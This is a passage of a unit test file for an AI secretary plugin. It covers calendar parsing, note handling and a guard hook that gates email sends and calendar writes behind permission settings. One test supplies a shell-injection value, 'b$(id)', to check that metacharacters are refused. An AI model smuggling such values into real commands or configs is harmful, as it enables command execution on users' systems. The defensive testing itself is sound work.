import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { spawnSync, spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { parseCalendar, occurrences, addEvent, rewriteEvent, freeSlots, mergeableRuns, applyMerges } from '../skills/secretary/scripts/lib/ics.mjs';
import { zonedToUtc, formatLocal, todayIn } from '../skills/secretary/scripts/lib/tz.mjs';
import { parseFrontmatter, setNoteFields, readNoteText } from '../skills/secretary/scripts/lib/yaml.mjs';
import { classify, classifyBash, decide } from '../skills/secretary/scripts/lib/guard.mjs';
import { createServer, listen, isLocalHost, resolveStatic } from '../skills/secretary/scripts/lib/server.mjs';
import { leadParagraph, briefingRest, triageBuckets, deadlineOf, eventLinks, cleanDescription, maskNumbers } from '../skills/secretary/scripts/lib/dashboard.mjs';
import { mapAppleEvents, appleSupported, appleEventsWithCache, AppleAccessError, appleCachePath } from '../skills/secretary/scripts/lib/apple.mjs';
import { loadConfig, defaultSettings } from '../skills/secretary/scripts/lib/config.mjs';
import { createResend, apiBase, buildSendPayload, redactKey, scrub, resendKey, readableReceived } from '../skills/secretary/scripts/lib/resend.mjs';
import { validateSettings } from '../skills/secretary/scripts/lib/wizard.mjs';
import { briefingJobs, claudeArgs, cronLine, cronLines, plist, studyJob, triageJob, bankJob, scheduledJobs, KINDS, WAIT_FOR_NETWORK, jobEnv, connectorLoginWarnings } from '../skills/secretary/scripts/lib/schedule.mjs';
import { unattendedTools } from '../skills/secretary/scripts/lib/unattended.mjs';

const here = path.dirname(fileURLToPath(import.meta.url));
const SEC = path.join(here, '..', 'skills', 'secretary', 'scripts', 'sec.mjs');
const NY = 'America/New_York';

// os.homedir() reads USERPROFILE on Windows and HOME elsewhere. Set both, or a test run
// on Windows reads and writes the real ~/.claude-secretary.json. APPDATA is where
// vault discovery finds Obsidian's own config on Windows.
const homeEnv = (home) => ({ HOME: home, USERPROFILE: home, APPDATA: path.join(home, 'AppData', 'Roaming') });
function withHome(home, fn) {
  const env = homeEnv(home);
  const prev = Object.fromEntries(Object.keys(env).map((k) => [k, process.env[k]]));
  Object.assign(process.env, env);
  try { return fn(); } finally {
    for (const [k, v] of Object.entries(prev)) { if (v === undefined) delete process.env[k]; else process.env[k] = v; }
  }
}

function sandbox() {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-test-'));
  const run = (...args) => {
    const r = spawnSync(process.execPath, [SEC, ...args], { env: { ...process.env, ...homeEnv(home), XDG_CACHE_HOME: path.join(home, '.cache'), SECRETARY_CONFIG: '' }, encoding: 'utf8' });
    let json = null; try { json = JSON.parse(r.stdout); } catch { /* not json */ }
    return { code: r.status, out: r.stdout, err: r.stderr, json };
  };
  return { home, run };
}

const FOREIGN = [
  'BEGIN:VCALENDAR', 'VERSION:2.0', 'PRODID:-//Other//EN',
  'BEGIN:VTIMEZONE', 'TZID:America/New_York', 'END:VTIMEZONE',
  'BEGIN:VEVENT', 'UID:class-1', 'DTSTART;TZID=America/New_York:20261102T100000', 'DTEND;TZID=America/New_York:20261102T105000',
  'RRULE:FREQ=WEEKLY;BYDAY=MO,WE,FR;UNTIL=20261211T235959Z', 'EXDATE;TZID=America/New_York:20261111T100000',
  'SUMMARY:EEL 3701 Lecture', 'X-APPLE-CUSTOM:keep-me', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:class-1', 'RECURRENCE-ID;TZID=America/New_York:20261113T100000',
  'DTSTART;TZID=America/New_York:20261113T130000', 'DTEND;TZID=America/New_York:20261113T135000', 'SUMMARY:EEL 3701 (moved)', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:allday-1', 'DTSTART;VALUE=DATE:20261126', 'DTEND;VALUE=DATE:20261128', 'SUMMARY:Thanksgiving break', 'TRANSP:TRANSPARENT', 'END:VEVENT',
  'BEGIN:VEVENT', 'UID:long-1', 'DTSTART:20261110T200000Z', 'DURATION:PT1H30M', 'SUMMARY:A very long summary line that definitely needs folding because it is longer than seventy five octets', 'END:VEVENT',
  'END:VCALENDAR', '',
].join('\r\n');

test('DST-correct wall-clock conversion', () => {
  // Nov 1 2026 is the US fall-back date
  assert.equal(new Date(zonedToUtc(2026, 10, 30, 10, 0, 0, NY)).toISOString(), '2026-10-30T14:00:00.000Z');
  assert.equal(new Date(zonedToUtc(2026, 11, 2, 10, 0, 0, NY)).toISOString(), '2026-11-02T15:00:00.000Z');
});

test('weekly RRULE with BYDAY, EXDATE and RECURRENCE-ID override', () => {
  const cal = parseCalendar(FOREIGN);
  const { events } = occurrences(cal, zonedToUtc(2026, 11, 9, 0, 0, 0, NY), zonedToUtc(2026, 11, 16, 0, 0, 0, NY), NY);
  const lect = events.filter((e) => e.uid === 'class-1').map((e) => `${formatLocal(e.start, NY)} ${e.summary}`);
  assert.deepEqual(lect, [
    '2026-11-09T10:00 EEL 3701 Lecture',
    // 11-11 excluded by EXDATE
    '2026-11-13T13:00 EEL 3701 (moved)',
  ]);
});

test('UNTIL stops the series; DURATION is honoured', () => {
  const cal = parseCalendar(FOREIGN);
  const { events } = occurrences(cal, zonedToUtc(2026, 12, 10, 0, 0, 0, NY), zonedToUtc(2026, 12, 20, 0, 0, 0, NY), NY);
  assert.deepEqual(events.filter((e) => e.uid === 'class-1').map((e) => formatLocal(e.start, NY)), ['2026-12-11T10:00']);
  const all = occurrences(cal, Date.UTC(2026, 10, 10), Date.UTC(2026, 10, 11), NY).events;
  const long = all.find((e) => e.uid === 'long-1');
  assert.equal(long.end - long.start, 90 * 60000);
  assert.match(long.summary, /seventy five octets$/);
});

test('editing preserves foreign events byte-for-byte', () => {
  const added = addEvent(FOREIGN, { uid: 'new-1', startMs: Date.UTC(2026, 10, 20, 15), endMs: Date.UTC(2026, 10, 20, 16), summary: 'New' });
  const before = parseCalendar(FOREIGN).events.map((e) => e.raw.join('\n'));
  const after = parseCalendar(added).events;
  assert.equal(after.length, before.length + 1);
  for (const raw of before) assert.ok(after.some((e) => e.raw.join('\n') === raw), 'foreign event changed');
  assert.ok(added.includes('X-APPLE-CUSTOM:keep-me'));
  assert.ok(added.includes('\r\n') && !/[^\r]\n/.test(added), 'line endings preserved');
  const removed = rewriteEvent(added, 'new-1', () => []);
  assert.equal(removed, FOREIGN);
});

test('free slots respect work hours, buffer and busy events', () => {
  const day = (h, m = 0) => zonedToUtc(2026, 11, 10, h, m, 0, NY);
  const slots = freeSlots({
    busy: [{ start: day(11), end: day(12) }], fromMs: day(0), toMs: day(23, 59), tz: NY,
    workDays: ['tue'], workStart: '09:00', workEnd: '17:00', durationMin: 60, bufferMin: 15,
  }).map((s) => `${formatLocal(s.start, NY)}-${formatLocal(s.end, NY).slice(11)}`);
  assert.deepEqual(slots, ['2026-11-10T09:00-10:45', '2026-11-10T12:15-17:00']);
});

test('frontmatter round-trip keeps unknown keys and formatting', () => {
  const text = '---\ntitle: Hello\ncustom:\n  nested: thing\ntags:\n  - a\n  - b\nstatus: open\n---\nBody\n';
  const next = setNoteFields(text, { status: 'done', due: '2026-11-12' });
  assert.match(next, /custom:\n {2}nested: thing/);
  const { data, body } = readNoteText(next);
  assert.equal(data.status, 'done');
  assert.equal(data.due, '2026-11-12');
  assert.deepEqual(data.tags, ['a', 'b']);
  assert.equal(body, 'Body\n');
  assert.deepEqual(parseFrontmatter('x: "a: b"\ny: [1, two]\nz: true'), { x: 'a: b', y: [1, 'two'], z: true });
});

test('CLI: permissions gate calendar writes', () => {
  const { run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', '~/V', '--set', 'timezone=America/New_York').code, 0);
  assert.equal(run('ics', 'add', '--summary', 'X', '--start', '2026-11-10T10:00', '--duration', '30').code, 4);
  assert.equal(run('ics', 'add', '--summary', 'X', '--start', '2026-11-10T10:00', '--duration', '30', '--confirmed').code, 0);
  assert.equal(run('init', '--non-interactive', '--set', 'permission_manage_calendar=off').code, 0);
  assert.equal(run('ics', 'add', '--summary', 'Y', '--start', '2026-11-10T11:00', '--duration', '30', '--confirmed').code, 3);
  assert.equal(run('can', 'send_email').code, 3);
  assert.equal(run('init', '--non-interactive', '--set', 'permission_send_email=banana').code, 1);
});

test('CLI: init does not overwrite settings already at the target vault', () => {
  const { home, run } = sandbox();
  const A = path.join(home, 'A'); const B = path.join(home, 'B');
  const settingsOf = (v) => readNoteText(fs.readFileSync(path.join(v, 'Secretary', 'Settings.md'), 'utf8')).data;

  // A is the real config; B is a second vault that leaves the pointer on B.
  assert.equal(run('init', '--non-interactive', '--vault', A, '--set', 'name=Real', '--set', `timezone=${NY}`).code, 0);
  assert.equal(run('init', '--non-interactive', '--vault', B, '--set', 'name=Other').code, 0);

  // Repoint at A. A already has its own Settings.md, so it must survive —
  // the pointer (B) must not decide what gets written to A.
  assert.equal(run('init', '--non-interactive', '--vault', A).code, 0);
  assert.equal(settingsOf(A).name, 'Real');
  assert.equal(settingsOf(A).timezone, NY);
});

test('CLI: init at a brand-new vault still inherits the previous settings', () => {
  const { home, run } = sandbox();
  const A = path.join(home, 'A'); const C = path.join(home, 'C');
  assert.equal(run('init', '--non-interactive', '--vault', A, '--set', 'name=Carried', '--set', `timezone=${NY}`).code, 0);
  assert.equal(run('init', '--non-interactive', '--vault', C).code, 0);
  const sC = readNoteText(fs.readFileSync(path.join(C, 'Secretary', 'Settings.md'), 'utf8')).data;
  assert.equal(sC.name, 'Carried');
  assert.equal(sC.timezone, NY);
});

test('CLI: foreign and recurring events need --force', () => {
  const { home, run } = sandbox();
  const ics = path.join(home, 'cal.ics');
  fs.writeFileSync(ics, FOREIGN);
  run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `calendar_file=${ics}`, '--set', 'timezone=America/New_York', '--set', 'permission_manage_calendar=auto');
  assert.equal(run('ics', 'delete', 'long-1').code, 4);
  assert.equal(run('ics', 'update', 'class-1', '--summary', 'Renamed', '--force').code, 0, 'recurring + foreign with force');
  const r = run('ics', 'delete', 'long-1', '--force');
  assert.equal(r.code, 0, r.err);
  const now = fs.readFileSync(ics, 'utf8');
  assert.ok(!now.includes('UID:long-1'));
  assert.ok(now.includes('SUMMARY:Renamed') && now.includes('SEQUENCE:1'));
  assert.ok(now.includes('SUMMARY:EEL 3701 (moved)'), 'override untouched');
  assert.ok(now.includes('X-APPLE-CUSTOM:keep-me'), 'unknown props kept on patched event');
});

for (const mode of ['folders', 'tags']) {
  test(`CLI: notes + views work with organize_by=${mode}`, () => {
    const { home, run } = sandbox();
    run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `organize_by=${mode}`, '--set', 'timezone=America/New_York');
    const today = new Intl.DateTimeFormat('en-CA', { timeZone: NY }).format(new Date());
    const f1 = run('note', 'new', '--type', 'followup', '--title', 'Send slides to Jane', '--field', 'kind=promise', '--field', `due=${today}`, '--field', 'counterpart=[[Jane Doe]]');
    assert.equal(f1.code, 0, f1.err);
    run('note', 'new', '--type', 'followup', '--title', 'Send slides to Jane'); // duplicate title
    run('note', 'new', '--type', 'person', '--title', 'Jane Doe', '--field', `birthday=${today.slice(5)}`, '--field', 'cadence_days=30', '--field', 'last_contact=2026-01-01');
    run('note', 'new', '--type', 'expense', '--title', 'Lunch with Jane', '--field', 'amount=42.5', '--field', 'category=Food', '--field', `date=${today}`, '--field', 'reimbursable=true');
    const due = run('followups', 'due').json;
    assert.equal(due.due.length, 1);
    assert.equal(due.due[0].kind, 'promise');
    assert.equal(run('find', '--type', 'followup').json.length, 2);
    const people = run('people', 'due').json;
    assert.equal(people.birthdays.length, 1);
    assert.equal(people.reconnect.length, 1);
    const exp = run('expenses', 'summary').json;
    assert.equal(exp.categories[0].spent, 42.5);
    assert.equal(exp.reimbursable_outstanding, 42.5);
    run('note', 'set', due.due[0].path, 'status=done');
    assert.equal(run('followups', 'due').json.due.length, 0);
    const root = path.join(home, 'V', 'Secretary');
    const files = fs.readdirSync(root, { recursive: true }).map(String);
    if (mode === 'tags') {
      assert.ok(files.includes('Send slides to Jane.md') && files.includes('Send slides to Jane 2.md'));
      const fm = readNoteText(fs.readFileSync(path.join(root, 'Jane Doe.md'), 'utf8')).data;
      assert.deepEqual(fm.tags, ['secretary/person']);
    } else {
      assert.ok(files.includes(path.join('Follow-ups', 'Send slides to Jane.md')));
      assert.ok(files.includes(path.join('Expenses', today.slice(0, 7), 'Lunch with Jane.md')));
    }
    const brief = run('briefing-data').json;
    assert.equal(brief.people.birthdays.length, 1);
  });
}

test('CLI: refuses to edit files outside the vault', () => {
  const { home, run } = sandbox();
  run('init', '--non-interactive', '--vault', path.join(home, 'V'));
  fs.writeFileSync(path.join(home, 'outside.md'), '---\na: 1\n---\n');
  const r = run('note', 'set', path.join(home, 'outside.md'), 'a=2');
  assert.equal(r.code, 1);
  assert.match(r.err, /outside the vault/);
});

test('CLI: publish template refuses shell metacharacters', () => {
  const { home, run } = sandbox();
  const ics = path.join(home, 'cal.ics'); fs.writeFileSync(ics, FOREIGN);
  run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `calendar_file=${ics}`, '--set', 'calendar_bucket=b$(id)', '--set', 'calendar_key=k');
  const r = run('ics', 'publish', '--dry-run');
  assert.equal(r.code, 1);
  assert.match(r.err, /metacharacters/);
});

test('CLI: key+=value builds lists; missing property matches false', () => {
  const { home, run } = sandbox();
  run('init', '--non-interactive', '--vault', path.join(home, 'V'));
  const r = run('note', 'new', '--type', 'meeting', '--title', '2026-11-10 Sync', '--field', 'attendees+=[[Jane Doe]]', '--field', 'attendees+=[[Sam Lee]]');
  assert.equal(r.code, 0, r.err);
  const data = readNoteText(fs.readFileSync(r.json.absolute, 'utf8')).data;
  assert.deepEqual(data.attendees, ['[[Jane Doe]]', '[[Sam Lee]]']);
  run('note', 'new', '--type', 'expense', '--title', 'A', '--field', 'amount=5', '--field', 'reimbursable=true');
  assert.equal(run('find', '--type', 'expense', '--where', 'reimbursable=true', '--where', 'reimbursed=false').json.length, 1);
});

test('skills follow the Agent Skills spec', () => {
  const root = path.join(here, '..', 'skills');
  for (const dir of fs.readdirSync(root)) {
    const text = fs.readFileSync(path.join(root, dir, 'SKILL.md'), 'utf8');
    const { data, body } = readNoteText(text);
    assert.equal(data.name, dir, `${dir}: name must match folder`);
    assert.match(data.name, /^[a-z0-9]+(-[a-z0-9]+)*$/);
    assert.ok(data.name.length <= 64);
    assert.ok(data.description && data.description.length <= 1024, `${dir}: description length ${data.description?.length}`);
    assert.ok(body.split('\n').length < 500, `${dir}: body too long`);
    for (const m of body.matchAll(/\]\((references\/[^)]+)\)/g)) assert.ok(fs.existsSync(path.join(root, dir, m[1])), `${dir}: missing ${m[1]}`);
  }
});

test('guard: classifies MCP tool calls into gated actions', () => {
  const cases = [
    ['mcp__claude_ai_Gmail__send_email', {}, 'send_email'],
    ['mcp__claude_ai_Gmail__create_draft', {}, null],
    ['mcp__claude_ai_Gmail__search_threads', {}, null],
    ['mcp__gmail__reply_to_thread', {}, 'send_email'],
    ['mcp__outlook__send_mail', {}, 'send_email'],
    ['mcp__claude_ai_Google_Calendar__create_event', { summary: 'x' }, 'manage_calendar'],
    ['mcp__claude_ai_Google_Calendar__create_event', { attendees: ['a@b.com'] }, 'send_invites'],
    ['mcp__claude_ai_Google_Calendar__list_events', {}, null],
    ['mcp__google-calendar__delete_event', {}, 'manage_calendar'],
    ['mcp__google-calendar__respond_to_event', {}, 'send_invites'],
    ['mcp__outlook__create_calendar_event', { attendees: [] }, 'manage_calendar'],
    ['mcp__claude_ai_Slack__slack_send_message', {}, 'contact_people'],
    ['mcp__slack__chat_post_message', {}, 'contact_people'],
    ['mcp__slack__search_messages', {}, null],
    // Gmail's read and filing tools take "message" as the object, not the verb (#48)
    ['mcp__claude_ai_Gmail__get_message', {}, null],
    ['mcp__claude_ai_Gmail__get_thread', {}, null],
    ['mcp__claude_ai_Gmail__list_drafts', {}, null],
    ['mcp__claude_ai_Gmail__trash_message', {}, null],
    ['mcp__claude_ai_Gmail__label_message', {}, null],
    ['mcp__claude_ai_Gmail__unlabel_message', {}, null],
    ['mcp__claude_ai_Gmail__mark_message_spam', {}, null],
    ['mcp__claude_ai_Gmail__update_message_labels', {}, null],
    ['mcp__outlook__get_messages', {}, null],
    ['mcp__claude_ai_Gmail__send_message', {}, 'send_email'],
    ['mcp__claude_ai_Gmail__reply', {}, 'send_email'],
    ['mcp__claude_ai_Gmail__forward', {}, 'send_email'],
    ['mcp__claude_ai_Gmail__send_draft', {}, 'send_email'],
    ['mcp__slack__message_user', {}, 'contact_people'],
    ['mcp__discord__send_dm', {}, 'contact_people'],
    ['mcp__teams__create_message', {}, 'contact_people'],
    ['mcp__slack__update_message', {}, 'contact_people'],
    ['mcp__twilio__send_sms', {}, 'contact_people'],
    ['mcp__github__create_issue', {}, null],
    ['mcp__memory__create_entities', {}, null],
    ['Bash', {}, null],
  ];
  for (const [name, input, want] of cases) assert.equal(classify(name, input), want, name);
  assert.equal(decide('send_email', 'auto'), null);
  assert.equal(decide('send_email', 'ask').permissionDecision, 'ask');
  assert.equal(decide('send_email', 'off').permissionDecision, 'deny');
  assert.equal(decide('send_email', null).permissionDecision, 'deny');
});

test('guard: classifies gated sec commands inside Bash command lines', () => {
  const S = 'send_email'; const C = 'manage_calendar';
  const cases = [
    // positives
    ['sec email send --to a@b.co --subject x --text y', [[S, false]]],
    ['sec email send --to a@b.co --subject x --text y --confirmed', [[S, true]]],
    ['node "/Users/x/.claude/plugins/cache/secretary/skills/secretary/scripts/sec.mjs" email send --confirmed --to a@b.co', [[S, true]]],
    ['RESEND_API_KEY=re_x FOO="a b" sec email send --to a@b.co', [[S, false]]],
    ['cd /tmp && sec ics list && sec ics add --summary X --start now --duration 30 --confirmed', [[C, true]]],
    ['sec ics list; sec ics delete abc', [[C, false]]],
    ['sec ics update abc --summary Y --confirmed --force || true', [[C, true]]],
    ['sec ics publish', [[C, true]]],
    ['sec ics merge --date today --confirmed', [[C, true]]],
    ['sec ics merge', [[C, false]]],
    ['/opt/plugin/bin/sec email send --to a@b.co --stdin <<\'EOF\'\nHello\nEOF', [[S, false]]],
    ['bash -c "sec email send --to a@b.co --confirmed"', [[S, true]]],
    ['echo "$(sec ics delete abc --confirmed)"', [[C, true]]],
    ['env -i nohup sec email send --to a@b.co', [[S, false]]],
    ['(sec email send --to a@b.co --confirmed)', [[S, true]]],
    ['sec ics add --summary A --confirmed && sec email send --to a@b.co --confirmed', [[C, true], [S, true]]],
    // options before the subcommand swallow the next word, exactly as sec parses them
    ['sec --to x@y.z email send --confirmed', [[S, true]]],
    ['sec --vault ~/V ics add --confirmed', [[C, true]]],
    ['sec --subject hi email send --to a@b.co --confirmed yes', [[S, true]]],
    ['sec --set a=b email send --confirmed', [[S, true]]],
    ['sec email --dry-run send', []], // --dry-run takes "send" as its value, so sec runs `email`
    ['sec ics add --dry-run --summary X --confirmed', [[C, true]]], // ics add has no dry run
    ['sec --help email send --confirmed', []],
    // shells, eval and wrappers
    ['bash -lc "sec email send --to a@b.co --confirmed"', [[S, true]]],
    ['sh -ec \'sec ics publish\'', [[C, true]]],
    ['zsh -o pipefail -c "sec email send --confirmed"', [[S, true]]],
    ['bash -l script.sh', []],
    ['eval "sec email send --to a@b.co --confirmed"', [[S, true]]],
    ['eval sec ics delete abc --confirmed', [[C, true]]],
    ['timeout 10s sec email send --to a@b.co --confirmed', [[S, true]]],
    ['timeout -k 5 -s KILL 30 sec ics add --summary X --confirmed', [[C, true]]],
    ['sudo -u casey HOME=/x sec email send --confirmed', [[S, true]]],
    ['sudo -E -- sec ics publish', [[C, true]]],
    ['nice -n 5 nohup sec email send --confirmed', [[S, true]]],
    ['nice -10 sec ics add --summary X', [[C, false]]],
    ['command sec email send --confirmed', [[S, true]]],
    ['exec -a foo sec email send --confirmed', [[S, true]]],
    ['time -p sec ics delete abc --confirmed', [[C, true]]],
    ['/usr/bin/env -u HOME FOO=1 sec email send --confirmed', [[S, true]]],
    ['env -S "sec email send --confirmed"', [[S, true]]],
    ['echo a@b.co | xargs -I{} sec email send --to {} --subject x --text y', [[S, true]]], // args arrive at run time
    ['xargs -n 1 sec ics delete', [[C, true]]],
    ['timeout 5 bash -c "eval sec email send --confirmed"', [[S, true]]],
    ['sec email send --to a@b.co --stdin <<\'END-X\'\nsec ics publish\nEND-X', [[S, false]]],
    ['cat <<-END.TXT\n\tsec email send --confirmed\n\tEND.TXT', []],
    ['command -v sec', []],
    ['timeout 10 sec email list', []],
    ['sudo -u casey sec ics list', []],
    ['eval "echo sec email send"', []],
    ['xargs -I{} sec email read {}', []],
    ['env FOO=bar node --import x.mjs /p/sec.mjs email send --dry-run --to a@b.co', []],
    // reserved words, grouping and redirects
    ['if true; then sec email send --confirmed; fi', [[S, true]]],
    ['if sec ics add --summary X --confirmed; then echo ok; fi', [[C, true]]],
    ['for x in 1 2; do sec ics add --summary $x --confirmed; done', [[C, true]]],
    ['while true; do sec email send --confirmed; break; done', [[S, true]]],
    ['{ sec email send --confirmed; }', [[S, true]]],
    ['! sec email send --confirmed', [[S, true]]],
    ['f() { sec ics publish; }; f', [[C, true]]],
    ['function f { sec email send --confirmed; }', [[S, true]]],
    ['case $x in y) sec email send --confirmed;; esac', [[S, true]]],
    ['sec email send --confirmed>out.txt', [[S, true]]],
    ['sec email send --to a@b.co --confirmed 2>err.log >out.txt', [[S, true]]],
    ['sec ics add --summary X >&2 --confirmed', [[C, true]]],
    ['sec email send --to a@b.co --stdin <<< "hi" --confirmed', [[S, true]]],
    ['sec email send --dry-run>preview.json', []],
    ['sec email list > inbox.json', []],
    // text that only mentions a command: escaped backticks and \$( in double quotes
    ['git commit -m "docs: explain \\`sec email send\\` gating"', []],
    ['gh pr create --title x --body "Run \\`sec ics add --confirmed\\` after \\$(sec email send)"', []],
    ['echo "price: \\$5 (sec email send)"', []],
    ['echo "today: `sec ics delete x --confirmed`"', [[C, true]]],
    ['echo "$(echo "$(sec email send --confirmed)")"', [[S, true]]],
    ['if [ -f x ]; then echo "sec email send"; fi', []],
    // commit and PR bodies written as "$(cat <<'EOF' … EOF\n)": a ")" in the body doesn't end the substitution
    ['gh pr create --title t --body "$(cat <<\'EOF\'\n1) run `sec email send --to a@b.co`\nEOF\n)"', []],
    ['git commit -m "$(cat <<\'EOF\'\nfix: x\n\na) b) then `sec ics delete X --confirmed` :)\nEOF\n)"', []],
    ['git commit -m "$(cat <<EOF\n- step 1) `sec email send --confirmed`\nEOF\n)" && git push', []],
    ['git commit -m "$(cat <<-"END-X"\n\t:) `sec ics publish`\n\tEND-X\n)"', []],
    ['gh pr create --body "$(cat <<\'EOF\'\nnever closed 1) `sec email send --confirmed`\n)"', []], // unsure: plain text
    ['git commit -m "$(cat <<\'EOF\'\nmsg\nEOF\n)" && sec email send --to a@b.co --confirmed', [[S, true]]],
    ['echo "$(cat <<\'EOF\'\nx)\nEOF\n)$(sec ics add --summary X --confirmed)"', [[C, true]]],
    // study plans and reschedules write calendar events
    ['sec study plan "CS101 Midterm" --units "U1, U2" --book', [[C, false]]],
    ['sec study plan CS101 Midterm --book --confirmed --publish', [[C, true]]],
    ['sec study plan X --book --dry-run', [[C, false]]],
    ['sec study reschedule', [[C, false]]],
    ['sec study reschedule --confirmed', [[C, true]]],
    ['node skills/secretary/scripts/sec.mjs study reschedule --confirmed', [[C, true]]],
    ['sec study engram link "CS101 Midterm"', [[C, false]]],
    ['sec study engram link "CS101 Midterm" --engram-plan p1 --confirmed --publish', [[C, true]]],
    // negatives: reads, previews, help, mentions in text, other programs
    ['sec study plan "CS101 Midterm" --units "U1, U2"', []],
    ['sec study reschedule --dry-run', []],
    ['sec study plan X --book --help', []],
    ['sec study scan', []],
    ['sec study sync', []],
    ['sec study status', []],
    ['sec study sessions --from today', []],
    ['sec study done cs101-s1', []],
    ['sec study booked "CS101 Midterm study plan" cs101-s1 --uid abc', []],
    ['sec study engram link "CS101 Midterm" --dry-run', []],
    ['sec study engram status', []],
    ['sec study engram link X --help', []],
    ['git commit -m "sec study plan X --book"', []],
    ['sec email list', []],
    ['sec email read abc --html', []],
    ['sec email status', []],
    ['sec email send --to a@b.co --dry-run', []],
    ['sec email send --help', []],
    ['sec ics list --from today', []],
    ['sec ics free --duration 30', []],
    ['sec ics publish --dry-run', []],
    ['sec ics show abc', []],
    ['sec can send_email', []],
    ['sec note new --type draft --title "Re" --body "then run sec email send; ok"', []],
    ['sec note new --type draft --title X --stdin <<\'EOF\'\nsec email send --to a@b.co --confirmed\nsec ics delete x\nEOF', []],
    ["echo 'sec email send --confirmed'", []],
    ["echo '$(sec email send)'", []],
    ['grep -r "sec email send" skills/', []],
    ['git commit -m "sec ics add"', []],
    ['secret email send', []],
    ['npm test', []],
    ['', []],
  ];
  for (const [cmd, want] of cases) assert.deepEqual(classifyBash(cmd).map((h) => [h.action, h.confirmed]), want, cmd);
  assert.deepEqual(classifyBash(undefined), []);
  assert.deepEqual(classifyBash('"unterminated \'quote <<'), []);
});

test('guard hook: end to end over stdin', () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-guard-'));
  const env = { ...process.env, ...homeEnv(home), SECRETARY_CONFIG: '' };
  const GUARD = path.join(here, '..', 'hooks', 'guard.mjs');
  const hook = (payload) => {
    const r = spawnSync(process.execPath, [GUARD], { env, input: JSON.stringify(payload), encoding: 'utf8' });
    assert.equal(r.status, 0);
    return r.stdout ? JSON.parse(r.stdout).hookSpecificOutput : null;
  };
  const send = { hook_event_name: 'PreToolUse', tool_name: 'mcp__claude_ai_Gmail__send_email', tool_input: { to: 'x@y.com' } };
  assert.equal(hook(send), null, 'no config -> stays out of the way');
  spawnSync(process.execPath, [SEC, 'init', '--non-interactive', '--vault', path.join(home, 'V')], { env });
  assert.equal(hook(send).permissionDecision, 'deny');
  assert.match(fs.readFileSync(path.join(home, 'V', 'Secretary', 'Log.md'), 'utf8'), /blocked by guard/);
  assert.equal(hook({ ...send, tool_name: 'mcp__claude_ai_Gmail__create_draft' }), null);
  assert.equal(hook({ ...send, tool_name: 'mcp__claude_ai_Google_Calendar__create_event', tool_input: {} }).permissionDecision, 'ask');
  spawnSync(process.execPath, [SEC, 'init', '--non-interactive', '--set', 'permission_send_email=auto'], { env });
  assert.equal(hook(send), null, 'auto -> defer to normal permissions');
  fs.writeFileSync(path.join(home, '.claude-secretary.json'), '{broken');
  assert.equal(hook(send).permissionDecision, 'deny', 'unreadable config fails closed');
  assert.equal(hook({ tool_name: 'mcp__github__create_issue', tool_input: {} }), null);
});

test('guard hook: gates sec email send and sec ics writes run through Bash', () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-guard-'));
  const env = { ...process.env, ...homeEnv(home), SECRETARY_CONFIG: '' };
  const GUARD = path.join(here, '..', 'hooks', 'guard.mjs');
  const hook = (command) => {
    const r = spawnSync(process.execPath, [GUARD], { env, input: JSON.stringify({ hook_event_name: 'PreToolUse', tool_name: 'Bash', tool_input: { command } }), encoding: 'utf8' });
    assert.equal(r.status, 0);
    return r.stdout ? JSON.parse(r.stdout).hookSpecificOutput.permissionDecision : null;
  };
  const sec = (...a) => spawnSync(process.execPath, [SEC, ...a], { env });
  const send = 'sec email send --to a@b.co --subject Hi --text yo';
  assert.equal(hook(`${send} --confirmed`), null, 'no config -> stays out of the way');
  sec('init', '--non-interactive', '--vault', path.join(home, 'V'));
  // off (default): denied and logged, even with --confirmed
  assert.equal(hook(`${send} --confirmed`), 'deny');
  assert.equal(hook(send), 'deny');
  assert.match(fs.readFileSync(path.join(home, 'V', 'Secretary', 'Log.md'), 'utf8'), /send_email \| sec \(Bash\) \| blocked by guard/);
  assert.equal(hook('sec email list'), null);
  assert.equal(hook(`${send} --dry-run`), null);
  assert.equal(hook('git commit -m "docs: explain \\`sec email send\\` gating"'), null, 'a commit message mentioning a command is not blocked');
  assert.equal(hook('if true; then sec email send --confirmed; fi'), 'deny');
  assert.equal(hook('gh pr create --title t --body "$(cat <<\'EOF\'\n1) run `sec email send --to a@b.co`\nEOF\n)"'), null, 'a PR body written with a heredoc is not blocked');
  // ask: the user is prompted when the command would act (--confirmed); sec refuses without it
  sec('init', '--non-interactive', '--set', 'permission_send_email=ask');
  assert.equal(hook(`${send} --confirmed`), 'ask');
  assert.equal(hook(send), null);
  assert.equal(hook('sec --to a@b.co email send --subject Hi --text yo --confirmed'), 'ask', 'options before the subcommand');
  assert.equal(hook('bash -lc "timeout 10s sec email send --to a@b.co --confirmed"'), 'ask');
  // manage_calendar defaults to ask
  assert.equal(hook('sec ics add --summary X --start now --duration 30 --confirmed'), 'ask');
  assert.equal(hook('sec ics publish'), 'ask');
  assert.equal(hook('sec ics list'), null);
  assert.equal(hook('sec ics merge --date today --confirmed'), 'ask', 'a merge deletes events');
  assert.equal(hook('sec ics merge --dry-run'), null);
  // the strictest answer wins in a chain
  sec('init', '--non-interactive', '--set', 'permission_manage_calendar=off');
  assert.equal(hook(`sec ics publish && ${send} --confirmed`), 'deny');
  // auto: silent
  sec('init', '--non-interactive', '--set', 'permission_send_email=auto');
  assert.equal(hook(`${send} --confirmed`), null);
  assert.equal(hook('npm test'), null);
  fs.writeFileSync(path.join(home, '.claude-secretary.json'), '{broken');
  assert.equal(hook(send), 'deny', 'unreadable config fails closed');
  assert.equal(hook('ls -la'), null);
});

test('dashboard: briefing lead paragraph skips headings and lists', () => {
  assert.equal(leadParagraph('# Briefing\n\n## Today\n- a\n- b\n\nTwo things need you:\nreply to [[Marcus Lee|Marcus]] **now**.\n\nMore.'), 'Two things need you: reply to Marcus now.');
  assert.equal(leadParagraph('## Only headings\n- list'), null);
});

test('dashboard: briefing body, triage buckets, deadlines and event links', () => {
